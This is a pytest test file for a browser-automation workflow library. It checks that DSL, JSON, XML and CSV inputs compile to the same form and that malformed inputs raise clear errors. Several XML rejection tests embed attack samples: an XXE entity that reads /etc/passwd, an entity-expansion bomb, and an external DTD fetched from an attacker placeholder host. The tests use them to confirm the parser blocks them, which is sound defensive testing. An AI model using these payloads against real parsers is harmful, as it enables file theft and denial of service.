"""JSON, XML and CSV parsers, plus cross-format equivalence."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

import nauto
from nauto import ir
from nauto.errors import ParseError
from nauto.parsers import Limits, detect_format

DSL = """
workflow("signup", env="TEST", variables={"base_url": "http://127.0.0.1:8000"})
goto("${base_url}/form.html")
fill("#name", "Ada")
select("#country", text="Japan")
check("#agree")
click("#submit")
wait_for("#result", "visible", timeout=5)
assert_text("#result", "Welcome, Ada!")
right_click("#menu", optional=True)
"""

JSON_DOC = {
    "name": "signup",
    "env": "TEST",
    "variables": {"base_url": "http://127.0.0.1:8000"},
    "steps": [
        {"action": "goto", "url": "${base_url}/form.html"},
        {"action": "fill", "selector": "#name", "value": "Ada"},
        {"action": "select", "selector": "#country", "text": "Japan"},
        {"action": "check", "selector": "#agree"},
        {"action": "click", "selector": "#submit"},
        {"action": "wait_for", "selector": "#result", "state": "visible", "timeout": 5},
        {"action": "assert_text", "selector": "#result", "text": "Welcome, Ada!"},
        {"action": "right_click", "selector": "#menu", "optional": True},
    ],
}

XML_DOC = """<workflow name="signup" env="TEST">
  <variables><var name="base_url">http://127.0.0.1:8000</var></variables>
  <goto url="${base_url}/form.html"/>
  <fill selector="#name">Ada</fill>
  <select selector="#country" text="Japan"/>
  <check selector="#agree"/>
  <click selector="#submit"/>
  <wait_for selector="#result" state="visible" timeout="5"/>
  <assert_text selector="#result">Welcome, Ada!</assert_text>
  <right_click selector="#menu" optional="true"/>
</workflow>"""

CSV_DOC = """action,target,value,options
var,base_url,http://127.0.0.1:8000
goto,${base_url}/form.html
fill,#name,Ada
select,#country,,text=Japan
check,#agree
click,#submit
wait_for,#result,visible,timeout=5
assert_text,#result,"Welcome, Ada!"
right_click,#menu,,optional=true
"""


def test_all_formats_compile_to_the_same_ir() -> None:
    dsl = nauto.loads(DSL, format="dsl")
    from_json = nauto.loads(json.dumps(JSON_DOC), format="json")
    from_xml = nauto.loads(XML_DOC, format="xml")
    from_csv = nauto.loads(CSV_DOC, format="csv", name="signup")
    assert from_json == dsl
    assert from_xml == dsl
    # CSV has no env column; everything else is identical.
    assert from_csv[0].steps == dsl[0].steps
    assert from_csv[0].variables == dsl[0].variables


def test_detect_format() -> None:
    assert detect_format("a/b.nauto") == "dsl"
    assert detect_format("X.JSON") == "json"
    assert detect_format("flow.tsv") == "tsv"
    with pytest.raises(ParseError, match="cannot infer the format"):
        detect_format("flow.yaml")


# ---------------------------------------------------------------- JSON
def test_json_shapes() -> None:
    one = {"name": "a", "steps": [{"action": "reload"}]}
    two = {"name": "b", "steps": [{"action": "back"}]}
    assert [w.name for w in nauto.loads(json.dumps(one), format="json")] == ["a"]
    assert [w.name for w in nauto.loads(json.dumps([one, two]), format="json")] == ["a", "b"]
    wrapped = json.dumps({"workflows": [one, two]})
    assert [w.name for w in nauto.loads(wrapped, format="json")] == ["a", "b"]
    unnamed = nauto.loads('{"steps": [{"action": "reload"}]}', format="json", name="fallback")
    assert unnamed[0].name == "fallback"


@pytest.mark.parametrize(
    ("document", "message"),
    [
        ('{"name": "a", "name": "b", "steps": []}', "duplicate key 'name'"),
        (
            '{"name": "a", "steps": [{"action": "sleep", "seconds": NaN}]}',
            "'NaN' is not valid JSON",
        ),
        ('{"name": "a", "steps": [{"action": "clik", "selector": "#a"}]}', "did you mean 'click'"),
        (
            '{"name": "a", "steps": [{"action": "click", "selectr": "#a"}]}',
            "did you mean 'selector'",
        ),
        ('{"name": "a", "stepz": []}', "did you mean 'steps'"),
        ('{"name": "a", "steps": [{"selector": "#a"}]}', "missing 'action'"),
        ('{"name": "a", "steps": []}', "at least one step"),
        ('{"name": "a", "steps": [1]}', "a step must be an object"),
        ('"just a string"', "expected a workflow object"),
        ("{", "Expecting property name"),
    ],
)
def test_json_errors(document: str, message: str) -> None:
    with pytest.raises(ParseError, match=message):
        nauto.loads(document, format="json")


def test_json_error_locations() -> None:
    document = json.dumps([{"name": "a", "steps": [{"action": "reload"}, {"action": "nope"}]}])
    with pytest.raises(ParseError) as caught:
        nauto.loads(document, format="json", source="flows.json")
    assert caught.value.location == "workflows.0.steps.1"
    assert str(caught.value).startswith("flows.json [workflows.0.steps.1]")


def test_json_limits() -> None:
    deep = "[" * 40 + "]" * 40
    with pytest.raises(ParseError, match="nested deeper than 32"):
        nauto.loads(deep, format="json")
    with pytest.raises(ParseError, match="larger than 10 bytes"):
        nauto.loads('{"name": "a"}', format="json", limits=Limits(max_bytes=10))
    many = json.dumps({"name": "a", "steps": [{"action": "reload"}] * 5})
    with pytest.raises(ParseError, match="too many steps"):
        nauto.loads(many, format="json", limits=Limits(max_steps=4))


# ---------------------------------------------------------------- XML
def test_xml_multiple_workflows_and_body_text() -> None:
    document = """<workflows>
      <workflow name="one"><log>hello ${name}</log></workflow>
      <workflow name="two" description="second"><type selector="#q">text</type></workflow>
    </workflows>"""
    first, second = nauto.loads(document, format="xml")
    assert isinstance(first.steps[0], ir.Log)
    assert first.steps[0].message == "hello ${name}"
    assert second.description == "second"
    assert isinstance(second.steps[0], ir.TypeText)
    assert second.steps[0].text == "text"


@pytest.mark.parametrize(
    ("document", "message"),
    [
        (
            '<?xml version="1.0"?><!DOCTYPE w [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
            '<workflow name="w"><log>&x;</log></workflow>',
            "DTDs",
        ),
        (
            '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;">]>'
            '<workflow name="w"><log>&lol2;</log></workflow>',
            "DTDs",
        ),
        (
            '<!DOCTYPE w SYSTEM "http://attacker.example/evil.dtd"><workflow name="w"/>',
            "DTDs",
        ),
        ('<workflow name="w"><bogus/></workflow>', "unknown action 'bogus'"),
        ('<workflow name="w"><click selector="#a">x</click></workflow>', "does not accept text"),
        (
            '<workflow name="w"><log message="a">b</log></workflow>',
            "both as an attribute and as text",
        ),
        ('<workflow name="w"><click selector="#a"><x/></click></workflow>', "cannot contain"),
        ('<workflow name="w" foo="1"><reload/></workflow>', "unknown <workflow> attribute"),
        ('<w:workflow xmlns:w="urn:x" name="w"><reload/></w:workflow>', "namespaces"),
        ("<steps/>", "root element must be"),
        ('<workflow name="w">text<reload/></workflow>', "unexpected text"),
        ('<workflow name="w"><reload/>', "no element found"),
    ],
)
def test_xml_rejections(document: str, message: str) -> None:
    with pytest.raises(ParseError, match=message):
        nauto.loads(document, format="xml")


def test_xml_reports_line_numbers() -> None:
    with pytest.raises(ParseError) as caught:
        nauto.loads('<workflow name="w">\n<reload>\n</workflow>', format="xml")
    assert caught.value.line == 3


# ---------------------------------------------------------------- CSV
def test_csv_grouping_comments_and_named_columns() -> None:
    document = (
        "﻿workflow,action,target,value,selector,timeout\n"
        "# a comment row\n"
        "first,goto,https://a.example\n"
        "second,click,,,#b,2\n"
        "first,log,done\n"
        "\n"
    )
    first, second = nauto.loads(document.encode("utf-8"), format="csv")
    assert first.name == "first"
    assert [step.action for step in first.steps] == ["goto", "log"]
    assert second.steps[0] == ir.Click(selector="#b", timeout=2)


def test_tsv() -> None:
    (workflow,) = nauto.loads("action\ttarget\tvalue\nfill\t#a\tx, y\n", format="tsv", name="t")
    assert workflow.steps[0] == ir.Fill(selector="#a", value="x, y")


@pytest.mark.parametrize(
    ("document", "message"),
    [
        ("target,value\ngoto,x\n", "must include an 'action' column"),
        ("action,selectr\nclick,#a\n", "did you mean 'selector'"),
        ("action,target\nclick,#a,extra\n", "row has 3 cells"),
        ("action,target,selector\nclick,#a,#b\n", "'selector' is set twice"),
        ("action,target,options\nwait_for,#a,state\n", "options must look like key=value"),
        ("action,target,value\nreload,x\n", "takes no 'target' column"),
        ("action,target\nvar\n", "a var row needs"),
        ('action,target\ngoto,"unterminated\n', "malformed CSV"),
        ("", "empty document"),
    ],
)
def test_csv_errors(document: str, message: str) -> None:
    with pytest.raises(ParseError, match=message):
        nauto.loads(document, format="csv")


def test_csv_reports_line_numbers() -> None:
    with pytest.raises(ParseError) as caught:
        nauto.loads("action,target\ngoto,https://a\nclik,#x\n", format="csv")
    assert caught.value.line == 3


def test_load_from_file(tmp_path: Path) -> None:
    path = tmp_path / "flow.csv"
    path.write_text("action,target\nreload\n", encoding="utf-8")
    (workflow,) = nauto.load(path)
    assert workflow.name == "flow"
    with pytest.raises(ParseError, match="cannot read file"):
        nauto.load(tmp_path / "missing.json")
    big = tmp_path / "big.json"
    big.write_bytes(b" " * 100)
    with pytest.raises(ParseError, match="larger than 50 bytes"):
        nauto.load(big, limits=Limits(max_bytes=50))
    binary = tmp_path / "bin.json"
    binary.write_bytes(b"\xff\xfe\x00")
    with pytest.raises(ParseError, match="not valid UTF-8"):
        nauto.load(binary)
